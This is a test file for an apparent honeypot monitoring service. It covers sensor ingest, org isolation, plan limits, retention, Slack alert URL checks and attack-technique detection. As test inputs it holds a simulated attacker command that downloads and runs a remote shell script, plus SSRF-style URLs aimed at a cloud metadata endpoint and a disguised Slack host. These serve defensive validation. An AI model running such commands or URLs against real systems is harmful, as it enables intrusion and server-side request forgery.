import { fetchRequestHandler } from "@trpc/server/adapters/fetch";
import { afterAll, afterEach, beforeAll, describe, expect, it, vi } from "vitest";

vi.mock("@clerk/nextjs/server", () => ({ clerkClient: async () => ({}), auth: async () => ({ userId: null }) }));

import { prisma } from "@/lib/db";
import { analyzeSession } from "@/lib/decoy-analysis";
import { POST } from "@/app/api/ingest/route";
import { appRouter } from "@/server/routers/_app";
import { enforceRetention } from "@/server/retention";

const RUN = `i${Date.now().toString(36)}`;
const orgA = `org_${RUN}_a`;
const orgB = `org_${RUN}_b`;
const caller = (orgId: string, role: "OWNER" | "MEMBER" = "OWNER") => appRouter.createCaller({ userId: `user_${orgId}`, orgId, role, ip: null, prisma });

async function cleanup() {
  await prisma.auditLog.deleteMany({ where: { orgId: { in: [orgA, orgB] } } });
  await prisma.organization.deleteMany({ where: { id: { in: [orgA, orgB] } } });
}
let key = "";
let sensorId = "";
beforeAll(async () => {
  await cleanup();
  await prisma.organization.createMany({ data: [orgA, orgB].map((id) => ({ id, name: id, slug: id })) });
  ({ key, id: sensorId } = await caller(orgA).sensor.create({ name: "edge" }));
});
afterEach(() => vi.unstubAllGlobals());
afterAll(async () => {
  await cleanup();
  await prisma.$disconnect();
});

const event = (id: string, extra: object = {}) => ({ id, session: "s1", protocol: "ssh", ip: "203.0.113.7", ts: Date.now(), kind: "connect", ...extra });
function post(events: unknown, bearer = key) {
  const body = JSON.stringify({ events });
  return POST(new Request("http://localhost/api/ingest", { method: "POST", body, headers: { authorization: `Bearer ${bearer}`, "content-length": String(Buffer.byteLength(body)) } }));
}

describe("sensor ingest", () => {
  it("answers invalid input with a readable message", async () => {
    const res = await fetchRequestHandler({
      endpoint: "/t",
      router: appRouter,
      req: new Request("http://localhost/t/sensor.setAlerts", { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ slackUrl: "https://evil.example/x" }) }),
      createContext: async () => ({ userId: `user_${orgA}`, orgId: orgA, role: "OWNER" as const, ip: null, prisma }),
    });
    expect(JSON.stringify(await res.json())).toContain('"message":"Use a https://hooks.slack.com/ webhook URL."');
  });

  it("refuses unknown keys, bad batches and large bodies", async () => {
    expect((await post([], "nope")).status).toBe(401);
    expect((await post([], `aes_${"x".repeat(43)}`)).status).toBe(401);
    expect((await post([event("bad", { ip: "not-an-ip" })])).status).toBe(400);
    expect((await POST(new Request("http://localhost/api/ingest", { method: "POST", body: "{}", headers: { authorization: `Bearer ${key}`, "content-length": "3000000" } }))).status).toBe(413);
  });

  it("stores a session once across retries and strips bytes Postgres rejects", async () => {
    const batch = [event("1"), event("2", { kind: "login_success", data: { username: "root", password: "a\0b\ud800" } }), event("3", { kind: "command", data: { input: "uname -a" } })];
    expect(await (await post(batch)).json()).toEqual({ stored: 3, dropped: 0 });
    expect(await (await post(batch)).json()).toEqual({ stored: 0, dropped: 0 });
    await post([event("4", { kind: "disconnect", ts: Date.now() + 86_400_000 })]);

    const { items } = await caller(orgA).session.list({});
    expect(items).toHaveLength(1);
    expect(items[0]).toMatchObject({ sourceIp: "203.0.113.7", loggedIn: true, _count: { events: 1 } });
    expect(items[0].endedAt!.getTime()).toBeLessThanOrEqual(Date.now());
    const full = await caller(orgA).session.get({ id: items[0].id });
    expect(full.events.find((e) => e.kind === "login_success")?.data).toEqual({ username: "root", password: "ab\ufffd" });
  });

  it("keeps sessions, sensors and the Slack URL inside the org and behind the admin role", async () => {
    const [mine] = (await caller(orgA).session.list({})).items;
    await expect(caller(orgB).session.get({ id: mine.id })).rejects.toMatchObject({ code: "NOT_FOUND" });
    await expect(caller(orgB).sensor.remove({ id: sensorId })).rejects.toMatchObject({ code: "NOT_FOUND" });
    expect((await caller(orgB).session.list({ cursor: mine.id })).items).toEqual([]);
    await expect(caller(orgA, "MEMBER").sensor.create({ name: "x" })).rejects.toMatchObject({ code: "FORBIDDEN" });
    await expect(caller(orgA, "MEMBER").sensor.getAlerts()).rejects.toMatchObject({ code: "FORBIDDEN" });
    const listed = await caller(orgA, "MEMBER").sensor.list();
    expect(listed).toMatchObject({ canManage: false, eventsPerDay: 2_000, sensors: [{ id: sensorId, sessionCount: 1 }] });
    expect(listed.sensors[0].usedToday).toBeGreaterThan(0);
    expect(JSON.stringify(listed)).not.toContain("keyHash");
    expect(await caller(orgA, "MEMBER").org.getCurrent()).not.toHaveProperty("alertSlackUrl");
  });

  it("enforces the plan's sensor count and daily events", async () => {
    await expect(caller(orgA).sensor.create({ name: "second" })).rejects.toMatchObject({ code: "FORBIDDEN" });
    await prisma.sensor.update({ where: { id: sensorId }, data: { usageCount: 1_999 } });
    expect(await (await post([event("q1"), event("q2")])).json()).toEqual({ stored: 1, dropped: 1 });
    await prisma.sensor.update({ where: { id: sensorId }, data: { usageDay: "2020-01-01" } });
    expect(await (await post([event("q2")])).json()).toEqual({ stored: 1, dropped: 0 });
  });

  it("alerts Slack once per quiet window, tries again after a failure, and only accepts Slack URLs", async () => {
    await expect(caller(orgA).sensor.setAlerts({ slackUrl: "http://169.254.169.254/latest" })).rejects.toMatchObject({ code: "BAD_REQUEST" });
    await expect(caller(orgA).sensor.setAlerts({ slackUrl: "https://hooks.slack.com@evil.test/x" })).rejects.toMatchObject({ code: "BAD_REQUEST" });
    await caller(orgA).sensor.setAlerts({ slackUrl: "https://hooks.slack.com/services/T0/B0/abc" });
    await prisma.sensor.update({ where: { id: sensorId }, data: { lastAlertAt: null } });

    const send = vi.fn().mockResolvedValueOnce(new Response("no", { status: 500 })).mockResolvedValue(new Response("ok"));
    vi.stubGlobal("fetch", send);
    vi.spyOn(console, "error").mockImplementationOnce(() => {});
    for (const session of ["a1", "a2", "a3"]) expect((await post([event(session, { session })])).status).toBe(200);
    expect(send).toHaveBeenCalledTimes(2);
    expect(JSON.parse(send.mock.calls[1][1].body).text).toContain("SSH connection from 203.0.113.7 on decoy edge");
  });

  it("deletes sessions past retention and with their sensor", async () => {
    const [s] = await prisma.decoySession.findMany({ where: { orgId: orgA }, take: 1 });
    await prisma.decoySession.update({ where: { id: s.id }, data: { startedAt: new Date(Date.now() - 8 * 86_400_000) } });
    await enforceRetention();
    expect(await prisma.decoySession.findUnique({ where: { id: s.id } })).toBeNull();
    await caller(orgA).sensor.remove({ id: sensorId });
    expect(await prisma.decoySession.count({ where: { orgId: orgA } })).toBe(0);
    expect((await post([])).status).toBe(401);
  });
});

describe("analyzeSession", () => {
  it("reports techniques with their evidence and collects indicators", () => {
    const fails = Array.from({ length: 3 }, () => ({ kind: "login_failed", data: {} }));
    const { techniques, iocs } = analyzeSession("203.0.113.7", [...fails, { kind: "command", data: { input: "cd /tmp; wget http://198.51.100.9/x.sh; sh x.sh" } }, { kind: "file", data: { sha256: "ab12" } }]);
    expect(techniques.map((t) => t.id)).toEqual(["T1110", "T1059.004", "T1105"]);
    expect(iocs).toEqual(["203.0.113.7", "http://198.51.100.9/x.sh", "ab12"]);
    expect(analyzeSession("203.0.113.7", [{ kind: "http", data: {} }]).techniques).toEqual([]);
  });
});
